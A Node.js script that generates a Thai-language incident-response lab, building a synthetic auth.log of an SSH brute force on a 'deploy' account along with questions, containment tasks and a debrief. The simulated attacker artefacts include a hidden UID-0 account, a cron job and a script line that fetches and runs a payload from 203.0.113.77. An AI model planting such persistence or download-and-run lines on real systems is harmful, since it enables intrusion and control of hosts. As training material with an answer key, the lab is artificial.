// สร้าง lab B2-L01 "คืนวันเสาร์ที่ deploy ถูกยึด" — ข้อมูลสังเคราะห์ seed คงที่, เฉลยคำนวณจากข้อมูลที่สร้างจริง
// รัน: node content/labs/gen/b2-l01.mjs  (เขียน content/labs/B2-L01.json)
import fs from 'node:fs'
import path from 'node:path'
import { fileURLToPath } from 'node:url'
const OUT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '../B2-L01.json')
let seed = 20261205
const rnd = () => { seed |= 0; seed = (seed + 0x6d2b79f5) | 0; let t = Math.imul(seed ^ (seed >>> 15), 1 | seed); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 4294967296 }
const ri = (a, b) => a + Math.floor(rnd() * (b - a + 1))
const pick = (a) => a[Math.floor(rnd() * a.length)]
const pad = (n) => String(n).padStart(2, '0')
const HOST = 'shop-server'
const ev = [] // {t: seconds, line}
let pid = 1500
const stamp = (t) => `Dec  5 ${pad(Math.floor(t / 3600))}:${pad(Math.floor(t / 60) % 60)}:${pad(t % 60)}`
const add = (t, proc, msg, usePid = true) => { ev.push({ t, line: `${stamp(t)} ${HOST} ${proc}${usePid ? `[${pid += ri(1, 9)}]` : ''}: ${msg}` }) }
const hms = (h, m, s) => h * 3600 + m * 60 + s
const sess = (t, user, uid, ip, how, dur) => {
  const p = ri(20000, 30000)
  add(t, 'sshd', `Accepted ${how} for ${user} from ${ip} port ${p} ssh2`)
  add(t + 1, 'systemd-logind', `New session ${ri(100, 900)} of user ${user}.`, false)
  add(t + 1, 'sshd', `pam_unix(sshd:session): session opened for user ${user}(uid=${uid}) by (uid=0)`)
  add(t + dur, 'sshd', `pam_unix(sshd:session): session closed for user ${user}`)
}
// ---- ปกติ: cron ทุกชั่วโมง
for (let h = 0; h < 24; h++) { const t = hms(h, 17, 1); add(t, 'CRON', 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)'); add(t + 1, 'CRON', 'pam_unix(cron:session): session closed for user root') }
// ---- ปกติ: ผู้ดูแลล็อกอินด้วยกุญแจ
const LEG = []
for (const [u, uid, ip, n] of [['somchai', 1000, '10.0.0.12', 7], ['nida', 1002, '10.0.0.31', 5], ['ansible', 1003, '10.0.0.5', 24]]) {
  for (let i = 0; i < n; i++) { const t = u === 'ansible' ? hms(i, ri(20, 50), ri(0, 59)) : hms(ri(8, 17), ri(0, 59), ri(0, 59)); sess(t, u, uid, ip, 'publickey', ri(60, 2400)); LEG.push(t) }
}
sess(hms(9, 5, 12), 'deploy', 1001, '10.0.0.12', 'publickey', 600); sess(hms(14, 30, 40), 'deploy', 1001, '10.0.0.12', 'publickey', 420)
sess(hms(10, 12, 3), 'nida', 1002, '10.0.0.31', 'password', 900) // รหัสผ่านที่ถูกต้องของคนในออฟฟิศ (ไม่ใช่การโจมตี)
// ---- FP: somchai พิมพ์รหัสผิดจากออฟฟิศ 3 ครั้งแล้วเข้าได้
for (let i = 0; i < 3; i++) add(hms(8, 52, 10 + i * 9), 'sshd', `Failed password for somchai from 10.0.0.12 port ${ri(30000, 60000)} ssh2`)
sess(hms(8, 53, 20), 'somchai', 1000, '10.0.0.12', 'publickey', 3000)
// ---- sudo ปกติ
for (const [h, m, cmd] of [[8, 54, '/usr/bin/apt update'], [9, 20, '/usr/bin/systemctl status nginx'], [11, 3, '/usr/bin/apt upgrade -y'], [15, 41, '/usr/bin/journalctl -u nginx']]) add(hms(h, m, ri(0, 59)), 'sudo', `somchai : TTY=pts/0 ; PWD=/home/somchai ; USER=root ; COMMAND=${cmd}`, false)
// ---- สแกนเนอร์ทั่วโลก: หลาย IP, ลองน้อยครั้ง ไม่สำเร็จ
const NAMES = ['admin', 'root', 'ubuntu', 'test', 'oracle', 'postgres', 'git', 'user', 'pi', 'guest', 'mysql', 'ftp', 'www', 'jenkins', 'nagios', 'support', 'dev', 'ec2-user', 'hadoop', 'tomcat']
const noise = []
for (let i = 0; i < 46; i++) { const ip = `${pick(['192.0.2', '198.51.100', '203.0.113'])}.${ri(100, 250)}`; if (ip.endsWith('.77') || ip.endsWith('.9')) continue; noise.push(ip) }
for (const ip of new Set(noise)) {
  const n = ri(1, 6); const t0 = ri(0, 86000)
  for (let i = 0; i < n; i++) {
    const u = pick(NAMES); const t = Math.min(86399, t0 + i * ri(3, 40)); const port = ri(30000, 60000)
    if (u !== 'root' && rnd() < 0.7) add(t, 'sshd', `Invalid user ${u} from ${ip} port ${port}`)
    add(t, 'sshd', `Failed password for ${u === 'root' ? 'root' : 'invalid user ' + u} from ${ip} port ${port} ssh2`)
    add(t + 2, 'sshd', `Connection closed by ${u === 'root' ? 'authenticating' : 'invalid'} user ${u} ${ip} port ${port} [preauth]`)
  }
}
// ---- สแกนเนอร์หนัก (ล้มเหลวทั้งหมด): 198.51.100.9 -> มากที่สุดแต่ไม่เคยเข้าได้
const SCAN = '198.51.100.9'
for (let i = 0; i < 380; i++) { const t = Math.floor((i / 380) * 86000) + ri(0, 150); const u = pick(['root', 'root', 'admin', 'ubuntu', 'test', 'pi']); const port = ri(30000, 60000); add(Math.min(t, 86399), 'sshd', `Failed password for ${u === 'root' ? 'root' : 'invalid user ' + u} from ${SCAN} port ${port} ssh2`) }
// ---- ผู้โจมตีจริง: 203.0.113.77
const ATK = '203.0.113.77'
const atkNames = new Set(); let atkFails = 0
const T0 = hms(2, 11, 3), T1 = hms(2, 38, 50)
for (let i = 0; i < 290; i++) {
  const t = T0 + Math.floor((i / 290) * (T1 - T0)); const late = i > 160
  const u = late ? 'deploy' : pick([...NAMES, 'deploy', 'deploy'])
  const port = ri(30000, 60000); atkNames.add(u); atkFails++
  if (!['root', 'deploy'].includes(u) && rnd() < 0.8) add(t, 'sshd', `Invalid user ${u} from ${ATK} port ${port}`)
  add(t, 'sshd', `Failed password for ${['root', 'deploy'].includes(u) ? u : 'invalid user ' + u} from ${ATK} port ${port} ssh2`)
}
const TOK = hms(2, 41, 7)
sess(TOK, 'deploy', 1001, ATK, 'password', 6 * 60 + 40)
const TU = hms(2, 42, 31)
add(TU, 'sudo', 'deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -o -u 0 -g 0 -M -s /bin/bash sysupdate', false)
add(TU + 1, 'useradd', 'new user: name=sysupdate, UID=0, GID=0, home=/home/sysupdate, shell=/bin/bash, from=/dev/pts/1')
add(TU + 11, 'sudo', 'deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/passwd sysupdate', false)
add(TU + 17, 'passwd', 'pam_unix(passwd:chauthtok): password changed for sysupdate')
add(hms(2, 44, 12), 'sudo', 'deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/tee /etc/cron.d/sysupdate', false)
add(hms(2, 45, 40), 'sudo', 'deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/tee /usr/local/bin/.sysupd', false)
// กลับเข้ามาอีกด้วยกุญแจที่ฝังไว้ (persistence ใช้งานได้)
sess(hms(3, 20, 12), 'deploy', 1001, ATK, 'publickey', 300); sess(hms(4, 55, 40), 'deploy', 1001, ATK, 'publickey', 180)
ev.sort((a, b) => a.t - b.t)
const authLog = ev.map((e) => e.line).join('\n') + '\n'
// ---- คำนวณเฉลยจากข้อมูลที่สร้างจริง
const L = authLog.split('\n').filter(Boolean)
const failed = L.filter((l) => l.includes('Failed password'))
const cnt = {}; for (const l of failed) { const ip = l.match(/from (\S+) port/)[1]; cnt[ip] = (cnt[ip] ?? 0) + 1 }
const top = Object.entries(cnt).sort((a, b) => b[1] - a[1])[0]
const accPw = L.filter((l) => l.includes('Accepted password'))
const atkAcc = L.filter((l) => l.includes(`Accepted password for deploy from ${ATK}`))
const atkNameSet = new Set(L.filter((l) => l.includes(`from ${ATK} port`) && (l.includes('Failed password') || l.includes('Invalid user'))).map((l) => l.match(/(?:for (?:invalid user )?|Invalid user )(\S+) from/)[1]))
const atkFailCount = L.filter((l) => l.includes('Failed password') && l.includes(`from ${ATK} `)).length
const firstFail = L.find((l) => l.includes(`from ${ATK} `))
const hhmmss = (l) => l.slice(7, 15)
console.log({ total: L.length, failed: failed.length, top, accPw: accPw.length, atkFailCount, distinct: atkNameSet.size, tok: hhmmss(atkAcc[0]), first: hhmmss(firstFail) })
const authFails = String(failed.length)
const passwdTxt = 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\nsyslog:x:104:110::/home/syslog:/usr/sbin/nologin\nsomchai:x:1000:1000:Somchai Admin:/home/somchai:/bin/bash\ndeploy:x:1001:1001:Deploy:/home/deploy:/bin/bash\nnida:x:1002:1002:Nida:/home/nida:/bin/bash\nansible:x:1003:1003:Ansible:/home/ansible:/bin/bash\nsysupdate:x:0:0::/home/sysupdate:/bin/bash\n'
const goodKey = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGoodBuildKeyXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXXX deploy@build-01'
const badKey = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEvilKeyYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYYY sys@update'
const lab = {
  id: 'B2-L01', module: 'B2', level: 'กลาง-ยาก', minutes: 60, learner: 'somchai',
  title: 'คืนวันเสาร์ที่ deploy ถูกยึด (สืบสวน → กักกัน → รายงาน)',
  story: 'ตี 5 มีแจ้งเตือนจากระบบเฝ้าระวังว่า shop-server มีบัญชีแปลกๆ คุณคือผู้ดูแลเวร (somchai) /var/log/auth.log ของเมื่อคืนมีเหตุการณ์ปกติปนกับสแกนอินเทอร์เน็ตตามปกติและการโจมตีจริงอย่างน้อย 1 เหตุ — ต้องแยกให้ออก ตอบคำถามจากข้อมูลจริง แล้วกักกันโดยไม่ทำให้ผู้ใช้ปกติใช้งานไม่ได้ ระวัง: IP ที่ล้มเหลวมากที่สุดไม่จำเป็นต้องเป็นตัวที่เข้ามาได้',
  host: HOST, login: false, uptime: '12 days, 3:41', nextPid: 9000,
  groups: { somchai: 1000, deploy: 1001, nida: 1002, ansible: 1003, sudo: 27, adm: 4, syslog: 110 },
  users: { somchai: { uid: 1000, primary: 'somchai', groups: ['sudo', 'adm'], home: '/home/somchai' }, deploy: { uid: 1001, primary: 'deploy', groups: [], home: '/home/deploy' }, nida: { uid: 1002, primary: 'nida', groups: [], home: '/home/nida' }, ansible: { uid: 1003, primary: 'ansible', groups: [], home: '/home/ansible' }, syslog: { uid: 104, primary: 'syslog', groups: ['adm'], home: '/home/syslog' } },
  passwords: { somchai: 'Admin#2026', root: 'not-given' },
  start: { user: 'somchai', cwd: '/home/somchai' },
  files: [
    { path: '/etc/passwd', owner: 'root', mode: '644', content: passwdTxt },
    { path: '/home/somchai', type: 'd', owner: 'somchai', mode: '750' },
    { path: '/home/deploy', type: 'd', owner: 'deploy', mode: '755' },
    { path: '/home/deploy/.ssh', type: 'd', owner: 'deploy', mode: '700' },
    { path: '/home/deploy/.ssh/authorized_keys', owner: 'deploy', mode: '644', content: goodKey + '\n' + badKey + '\n' },
    { path: '/var/log', type: 'd', owner: 'root', mode: '755' },
    { path: '/var/log/auth.log', owner: 'root', group: 'adm', mode: '640', content: authLog },
    { path: '/etc/cron.d', type: 'd', owner: 'root', mode: '755' },
    { path: '/etc/cron.d/sysstat', owner: 'root', mode: '644', content: '5-55/10 * * * * root command -v debian-sa1 > /dev/null && debian-sa1 1 1\n' },
    { path: '/etc/cron.d/sysupdate', owner: 'root', mode: '644', content: '# system update helper\n*/10 * * * * root /usr/local/bin/.sysupd >/dev/null 2>&1\n' },
    { path: '/usr/local/bin', type: 'd', owner: 'root', mode: '755' },
    { path: '/usr/local/bin/.sysupd', owner: 'root', mode: '755', content: '#!/bin/bash\n# beacon every 10 minutes\ncurl -s http://203.0.113.77/u -o /tmp/.u && sh /tmp/.u\n' },
    { path: '/tmp', type: 'd', owner: 'root', mode: '1777' },
  ],
  processes: [
    { pid: 1, user: 'root', cmd: '/sbin/init splash', cpu: 0, mem: 0.3, ppid: 0, stat: 'Ss', start: 'Nov23', time: '0:21', vsz: 168000, rss: 11800 },
    { pid: 1110, user: 'root', cmd: 'sshd: /usr/sbin/sshd -D [listener]', cpu: 0, mem: 0.1, ppid: 1, stat: 'Ss', start: 'Nov23', time: '0:09', vsz: 15400, rss: 7300, unit: 'ssh' },
    { pid: 1204, user: 'root', cmd: '/usr/sbin/cron -f', cpu: 0, mem: 0.1, ppid: 1, stat: 'Ss', start: 'Nov23', time: '0:02', vsz: 9000, rss: 3100, unit: 'cron' },
    { pid: 7421, user: 'root', cmd: '/bin/bash /usr/local/bin/.sysupd', cpu: 0.1, mem: 0.1, ppid: 1, stat: 'S', start: '02:44', time: '0:00', vsz: 8000, rss: 3000 },
  ],
  services: [
    { name: 'ssh', desc: 'OpenBSD Secure Shell server', file: '/usr/lib/systemd/system/ssh.service', enabled: true, active: true, pid: 1110, restart: true, proc: { user: 'root', cmd: 'sshd: /usr/sbin/sshd -D [listener]', cpu: 0, mem: 0.1, stat: 'Ss' } },
    { name: 'cron', desc: 'Regular background program processing daemon', file: '/usr/lib/systemd/system/cron.service', enabled: true, active: true, pid: 1204, restart: true, proc: { user: 'root', cmd: '/usr/sbin/cron -f', cpu: 0, mem: 0.1, stat: 'Ss' } },
  ],
  journal: [], crontabs: { somchai: '# m h dom mon dow command\n' },
  last: ['somchai  pts/0        10.0.0.12        Sat Dec  5 08:53   still logged in', 'deploy   pts/1        203.0.113.77     Sat Dec  5 04:55 - 04:58  (00:03)', 'deploy   pts/1        203.0.113.77     Sat Dec  5 03:20 - 03:25  (00:05)', 'deploy   pts/1        203.0.113.77     Sat Dec  5 02:41 - 02:47  (00:06)'],
  who: ['somchai pts/0        2026-12-05 08:53 (10.0.0.12)'],
  goals: [
    { id: 'g1', text: 'ดูรูปแบบ log: เปิด 5 บรรทัดแรกของ /var/log/auth.log ด้วย head', check: { type: 'ran', re: '^head\\s.*auth\\.log' }, hints: ['head -n 5 ไฟล์', 'ไฟล์อยู่ที่ /var/log/auth.log', 'head -n 5 /var/log/auth.log'] },
    { id: 'q1', text: 'คำถาม: ใน auth.log มีบรรทัด "Failed password" ทั้งหมดกี่บรรทัด', check: { type: 'answer', accept: [authFails] }, hints: ['grep -c "Failed password" ไฟล์', 'ใช้ -c นับบรรทัดที่ตรง', 'grep -c "Failed password" /var/log/auth.log'] },
    { id: 'q2', text: 'คำถาม: IP ใดล้มเหลวมากที่สุด (ใช้ grep | awk | sort | uniq -c | sort -rn)', check: { type: 'answer', accept: [top[0]] }, hints: ['IP อยู่หลังคำว่า from', 'grep "Failed password" f | awk \'{print $(NF-3)}\' | sort | uniq -c | sort -rn | head', 'ลองดูคอลัมน์ของบรรทัดที่ Failed password ก่อนเลือกเลขฟิลด์'] },
    { id: 'q3', text: 'คำถาม: มีการล็อกอินสำเร็จด้วย รหัสผ่าน (Accepted password) กี่ครั้งตลอดทั้งวัน และ IP ใดคือผู้โจมตีที่เข้าได้ (ตอบเป็น IP) — อย่าสับสนกับ IP ที่ล้มเหลวมากที่สุด', check: { type: 'answer', accept: [ATK] }, hints: ['grep "Accepted password" ไฟล์', 'มี 2 บรรทัด: คนหนึ่งมาจาก IP ภายใน 10.0.0.x อีกคนมาจากภายนอก', 'ผู้ที่ล้มเหลวหลายร้อยครั้งก่อนสำเร็จคือผู้โจมตี ตรวจนับความล้มเหลวของ IP ภายนอกนั้น'] },
    { id: 'q4', text: 'คำถาม: ผู้โจมตีล็อกอินสำเร็จครั้งแรกเวลาใด (รูปแบบ HH:MM:SS)', check: { type: 'answer', accept: [hhmmss(atkAcc[0])] }, hints: ['grep "Accepted password" ไฟล์ แล้วดูคอลัมน์เวลา', 'เลือกบรรทัดจาก IP ภายนอก', 'ดูฟิลด์ที่ 3 ของบรรทัดนั้น'] },
    { id: 'q5', text: `คำถาม: ผู้โจมตีลองรหัสผ่านทั้งหมดกี่ครั้ง ("Failed password" จาก IP นั้น)`, check: { type: 'answer', accept: [String(atkFailCount)] }, hints: ['grep "Failed password" f | grep IP | wc -l', 'ใช้ IP ที่ได้จาก q3', `grep "Failed password" /var/log/auth.log | grep ${ATK} | wc -l`] },
    { id: 'q6', text: 'คำถาม: ผู้โจมตีเริ่มลองเวลาใด (บรรทัดแรกที่มี IP นั้น, รูปแบบ HH:MM:SS) และใช้เวลากี่นาทีก่อนเข้าได้ — ตอบเฉพาะเวลาเริ่ม', check: { type: 'answer', accept: [hhmmss(firstFail)] }, hints: ['grep IP ไฟล์ | head -n 1', 'เวลาอยู่คอลัมน์ที่ 3', `grep ${ATK} /var/log/auth.log | head -n 1`] },
    { id: 'q7', text: 'คำถาม: หลังเข้าได้ ผู้โจมตีสร้างบัญชีอะไร (ดูบรรทัด sudo/useradd)', check: { type: 'answer', accept: ['sysupdate'] }, hints: ['grep useradd ไฟล์', 'หรือ grep sudo | grep deploy', 'ดูค่า name= ในบรรทัด new user'] },
    { id: 'q8', text: 'คำถาม: นอกจาก root มีบัญชีใดที่ UID = 0 ใน /etc/passwd (บัญชีซ่อนสิทธิ์สูงสุด)', check: { type: 'answer', accept: ['sysupdate'] }, hints: ["awk -F: '$3==0 {print $1}' /etc/passwd", 'UID เป็นฟิลด์ที่ 3', "ถ้า awk -F ใช้ไม่ได้ ใช้ grep ':0:0:' /etc/passwd"] },
    { id: 'q9', text: 'คำถาม: ไฟล์ใดทำให้ผู้โจมตีกลับมารันงานทุก 10 นาที (ตอบ path เต็มของไฟล์ที่อยู่ใน /etc/cron.d)', check: { type: 'answer', accept: ['/etc/cron.d/sysupdate'] }, hints: ['ls /etc/cron.d', 'cat ไฟล์ที่ชื่อไม่คุ้น', 'cat /etc/cron.d/sysupdate'] },
    { id: 'q10', text: 'คำถาม: IP 10.0.0.12 ที่ล้มเหลว 3 ครั้งช่วง 08:52 เป็นผู้โจมตีหรือไม่ (ตอบ ใช่ หรือ ไม่ใช่)', check: { type: 'answer', accept: ['ไม่ใช่', 'ไม่', 'no'] }, hints: ['ดูว่าหลังล้มเหลว เข้าได้ด้วยวิธีใด และเป็น IP ภายในที่รู้จักไหม', 'grep 10.0.0.12 ไฟล์ | head', 'เป็นผู้ดูแล somchai พิมพ์รหัสผิดแล้วเข้าด้วยกุญแจ (publickey) — กักกันผิดคนจะทำให้ผู้ดูแลเข้าไม่ได้'] },
    { id: 't1', text: 'กักกัน 1/5: ปิดกั้น IP ผู้โจมตีไม่ให้เข้ามาใหม่ (sudo ufw deny from IP) — ห้ามบล็อก IP ภายใน', check: { type: 'fwBlocksIn', ip: ATK }, hints: ['ufw deny from IP', 'ต้องใช้ sudo และ ufw enable ก่อน', `sudo ufw enable && sudo ufw deny from ${ATK}`] },
    { id: 't2', text: 'กักกัน 2/5: หยุดโปรเซส beacon ที่ผู้โจมตีทิ้งไว้ (ดูด้วย ps aux)', check: { type: 'procGone', name: '.sysupd' }, hints: ['ps aux | grep sysupd', 'sudo kill PID', 'sudo kill 7421'] },
    { id: 't3', text: 'กักกัน 3/5: ลบไฟล์ cron ที่ผู้โจมตีสร้าง', check: { type: 'missing', path: '/etc/cron.d/sysupdate' }, hints: ['rm ต้องใช้ sudo', 'ไฟล์อยู่ใน /etc/cron.d', 'sudo rm /etc/cron.d/sysupdate'] },
    { id: 't4', text: 'กักกัน 4/5: ลบสคริปต์ที่ซ่อนอยู่ /usr/local/bin/.sysupd', check: { type: 'missing', path: '/usr/local/bin/.sysupd' }, hints: ['ไฟล์ขึ้นต้นด้วยจุด (ซ่อน) ls -a ดูได้', 'sudo rm', 'sudo rm /usr/local/bin/.sysupd'] },
    { id: 't5', text: 'กักกัน 5/5: ลบกุญแจของผู้โจมตี (sys@update) ออกจาก /home/deploy/.ssh/authorized_keys โดยเก็บกุญแจจริง deploy@build-01 ไว้ (ใช้ sudo sed … > ไฟล์ชั่วคราว แล้ว sudo cp ทับ)', check: { type: 'fileLines', path: '/home/deploy/.ssh/authorized_keys', re: 'deploy@build-01$', min: 1 }, hints: ['โฟลเดอร์ .ssh เป็นของ deploy (700) ต้องอ่านด้วย sudo', "sudo sed '/sys@update/d' ไฟล์ > /tmp/k  (redirect เขียน /tmp ด้วยสิทธิ์เรา) แล้ว sudo cp /tmp/k ไฟล์เดิม", "sudo sed '/sys@update/d' /home/deploy/.ssh/authorized_keys > /tmp/k && sudo cp /tmp/k /home/deploy/.ssh/authorized_keys"] },
  ],
  debrief: `สรุปเหตุ: ผู้โจมตี ${ATK} ลองรหัสผ่าน ${atkFailCount} ครั้งใน ~28 นาที (เริ่ม ${hhmmss(firstFail)}) ด้วยรายชื่อบัญชีทั่วไป ${atkNameSet.size} ชื่อ แล้วเจาะบัญชี deploy ที่รหัสอ่อนได้ ${hhmmss(atkAcc[0])} (Accepted password — ต่างจากปกติที่ deploy เข้าด้วยกุญแจจาก 10.0.0.12) จากนั้นภายใน 4 นาที: useradd บัญชี UID 0 ชื่อ sysupdate, ตั้งรหัส, สร้าง /etc/cron.d/sysupdate และสคริปต์ .sysupd (beacon ทุก 10 นาที), เพิ่มกุญแจ sys@update ใน authorized_keys แล้วกลับเข้ามาด้วยกุญแจตอน 03:20 และ 04:55 (persistence ใช้งานได้จริง) ตัวหลอกที่ต้องไม่หลงทาง: ${top[0]} ล้มเหลวมากที่สุด (${top[1]} ครั้ง) แต่ไม่เคยเข้าได้ — สแกนเนอร์ทั่วไป; 10.0.0.12 ล้มเหลว 3 ครั้งแล้วเข้าด้วยกุญแจ — ผู้ดูแลพิมพ์ผิด บทเรียนเชิงตรวจจับ: กฎ "ล้มเหลวหลายร้อยแล้วสำเร็จด้วย password จาก IP เดียว" (B6-05) จะดังตอน ${hhmmss(atkAcc[0])} และกฎ "useradd UID 0 / เขียน /etc/cron.d ผ่าน sudo" จะดังภายใน 4 นาที เชิงป้องกัน: ปิด PasswordAuthentication, MFA/กุญแจเท่านั้น, fail2ban (B1-03), auditd บน /etc/passwd และ /etc/cron.d (B1-06) ขั้นต่อไปที่ผู้ตอบสนองต้องทำ: เปลี่ยนรหัส/กุญแจที่เกี่ยวข้อง ลบบัญชี sysupdate ด้วย userdel (ในจริง), ตรวจเครื่องอื่นด้วย IOC (IP ${ATK}, บัญชี sysupdate, ไฟล์ .sysupd), เปิด case และเขียนรายงาน (B5-08, B9-02)`,
}
fs.writeFileSync(OUT, JSON.stringify(lab))
console.log('wrote', OUT, fs.statSync(OUT).size, 'bytes; auth lines', L.length)
